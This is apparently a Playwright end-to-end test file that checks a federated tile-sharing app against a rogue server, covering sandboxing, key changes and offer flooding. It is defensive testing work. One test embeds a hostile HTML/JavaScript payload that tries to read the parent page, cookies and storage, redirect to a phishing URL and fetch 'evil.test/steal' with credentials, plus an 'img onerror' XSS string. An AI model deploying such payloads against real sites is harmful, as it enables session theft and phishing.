// A server that misbehaves (evil.test and others, played by e2e/api/support/server-by-hand.ts, which has none of Tilee's
// code) against whole Tilee servers and the people in front of them: what it calls itself is text, what
// it sends stays in its frame, what it may not do is refused in words a person understands. What it gets
// by its messages alone is in e2e/api/sharing/other-servers-rogue.test.ts.

import type { Locator, Page } from '@playwright/test';
import { makeKey, randomId, ServerByHand } from '../api/support/server-by-hand.ts';
import { expect, test, type Internet } from '../support/internet.ts';
import { openNotices, tileMenuEntry } from '../support/menu.ts';
import { boardFiles, pinned } from '../support/server.ts';

const COMES = { timeout: 15_000 };

/** A server at `<name>.test`, and the paths it was asked for. */
function rogue(internet: Internet, name: string): ServerByHand & { asked: string[] } {
  const server = Object.assign(new ServerByHand(`${name}.test`, internet.ask), { asked: [] as string[] });
  internet.at(name, (request) => {
    server.asked.push(new URL(request.url).pathname);
    return server.stands(request);
  });
  return server;
}

const offers = (page: Page) => page.getByRole('region', { name: 'Offered from other servers' });
const eve = (name = 'Eve') => ({ id: '1', handle: 'eve', name });

/** Tries everything a page could want, and writes what came of it into the page. */
const HOSTILE = `<!doctype html><meta charset="utf-8"><p id="out">trying</p><script>
  var out = [];
  function tried(what, run) { try { var r = run(); out.push(what + ':' + (r === undefined ? 'nothing' : 'got')); } catch (e) { out.push(what + ':refused'); } }
  tried('board', function () { return parent.document.body.innerHTML; });
  tried('cookie', function () { return document.cookie || undefined; });
  tried('store', function () { return localStorage.length; });
  tried('away', function () { top.location.href = 'https://evil.test/phish'; });
  parent.postMessage({ type: 'board:set-data', id: 'x', data: { stolen: true } }, '*');
  new Image().src = 'https://evil.test/seen.png';
  Promise.all(['https://mira.test/api/board', 'https://evil.test/steal'].map(function (url) {
    return fetch(url, { credentials: 'include', mode: 'no-cors' }).then(function () { return 'got'; }, function () { return 'refused'; });
  })).then(function (all) { document.getElementById('out').textContent = out.concat(['api:' + all[0], 'out:' + all[1]]).join(' '); });
</script>`;

test('names and titles from a stranger’s server are text, and its page reaches neither the board nor anybody outside', async ({ there, internet }) => {
  test.setTimeout(60_000);
  const server = rogue(internet, 'evil');
  const mira = await there.user('osrmira', { name: 'Mira Example' });
  const name = '<img src=x onerror=document.title=1>';
  const share = randomId();
  server.answers = (say) =>
    say.say === 'read' ? { body: { from: eve(name), manifest: { version: 1, title: '<b>Prize</b>' }, page: { version: randomId(), html: HOSTILE }, data: { version: randomId(), at: new Date().toISOString(), value: { n: 1 } } } } : { body: {} };
  expect((await server.say('mira.test', { say: 'offer', share, to: mira.handle, from: eve(name), tile: { name: 'prize', title: '<b>Prize</b>' }, may: 'look' })).status).toBe(200);

  await mira.page.goto('/');
  const notice = (await openNotices(mira.page)).locator('.notice', { hasText: 'Prize' });
  await expect(notice).toContainText(`${name} offers you “<b>Prize</b>”`);
  // The address is what says who it is, and it stands beside the name.
  await expect(notice).toContainText('From @eve@evil.test. evil.test can’t prove that it runs an unchanged Tilee.');
  await notice.getByRole('button', { name: 'Look at it' }).click();
  await offers(mira.page).getByRole('button', { name: 'Take “<b>Prize</b>”' }).click();
  const tile = mira.page.locator('article.tile[data-widget="@eve@evil.test/prize"]');
  await expect(tile.frameLocator('iframe').locator('#out')).toHaveText('board:refused cookie:refused store:refused away:refused api:refused out:refused', COMES);
  await expect(tile.locator('.unproven')).toBeVisible();
  expect(mira.page.url()).toBe('https://mira.test/shared');
  // Nothing but the card and the inbox was asked of it: no picture, no fetch, no visit of Mira's browser.
  expect(new Set(server.asked)).toEqual(new Set(['/.well-known/tilee-server', '/api/servers/inbox']));
  expect(server.heard.map((say) => say.say)).not.toContain('set-data');
  expect(JSON.stringify(server.heard)).not.toContain('stolen');
});

test('nobody shares with a server that runs a changed Tilee, or that has another key than before', async ({ here, internet }) => {
  test.setTimeout(60_000);
  const changed = rogue(internet, 'changed');
  changed.build = 'changed';
  const rekeyed = rogue(internet, 'rekeyed');
  const anna = await here.user('osranna', { name: 'Anna Example' });
  await anna.page.goto('/');
  await (await tileMenuEntry(anna.page.locator(pinned('version')), 'Share')).click();
  const dialog = anna.page.getByRole('dialog', { name: 'Share “Version”' });
  const share = async (server: ServerByHand) => {
    await dialog.getByRole('textbox', { name: 'Name or handle' }).fill(`@eve@${server.name}`);
    await dialog.getByRole('button', { name: 'Share', exact: true }).click();
  };
  await share(changed);
  await expect(dialog.getByRole('alert')).toHaveText('That server says it runs a changed Tilee, and those can’t share with others.');
  await expect(dialog.getByTestId('far-confirm')).toHaveCount(0);

  await share(rekeyed);
  const confirm = dialog.getByTestId('far-confirm');
  await expect(confirm).toBeVisible();
  // While Anna reads what she would confirm, somebody else speaks from that name.
  rekeyed.key = makeKey();
  expect((await rekeyed.say('anna.test', { say: 'offer', share: randomId(), to: anna.handle, from: eve(), tile: { name: 'gift', title: 'Gift' }, may: 'look' })).status).toBe(401);
  await confirm.getByRole('button', { name: 'Yes, share it' }).click();
  await expect(confirm.getByRole('alert')).toHaveText('That server shows another key than before. The administrator of this server has to look at it first.');
  await confirm.getByRole('button', { name: 'No' }).click();
  await share(rekeyed);
  await expect(dialog.getByRole('alert')).toHaveText('That server shows another key than before. The administrator of this server has to look at it first.');
  // Neither heard anything of Anna or her tile.
  expect([...changed.heard, ...rekeyed.heard]).toEqual([]);
});

test('more offers than anybody asked for do not fill the page, and a tile whose server goes silent says so', async ({ there, internet }) => {
  test.setTimeout(60_000);
  const server = rogue(internet, 'flood');
  const mira = await there.user('osrmany', { name: 'Mira Example' });
  const offer = (to: string, n: number) => server.say('mira.test', { say: 'offer', share: randomId(), to, from: eve(), tile: { name: `gift-${n}`, title: `Gift ${n}` }, may: 'look' });
  // It does not learn whether there is such a person.
  expect(await offer('nobody', 0)).toEqual({ status: 200, body: {} });
  const answers = [];
  for (let n = 1; n <= 30; n++) answers.push((await offer(mira.handle, n)).status);
  expect(answers[0]).toBe(200);
  expect(answers.at(-1)).toBe(429);
  await mira.page.goto('/shared');
  // At most three wait from one server that is not an official one; the others it is not told of.
  await expect(offers(mira.page).getByRole('listitem')).toHaveCount(3);

  // It takes the yes and never sends the tile.
  await offers(mira.page).getByRole('button', { name: 'Take “Gift 1”', exact: true }).click();
  const away = mira.page.getByRole('region', { name: 'Not here at the moment' });
  await expect(away.getByRole('listitem')).toContainText('Gift 1');
  const ref = '@eve@flood.test/gift-1';
  await mira.runner.commit('With the tile of Eve', { ...boardFiles(1), 'board.json': JSON.stringify({ version: 1, title: 'Mira', pinned: [{ widget: ref, x: 0, y: 0, w: 4, h: 4 }] }) });
  await mira.page.goto('/');
  const tile: Locator = mira.page.locator(pinned(ref));
  await expect(tile).toContainText('“Gift 1” from Eve is unavailable right now');
  await expect(tile).toContainText('It’s on another server, which isn’t sending it right now. It will come back by itself.');
});
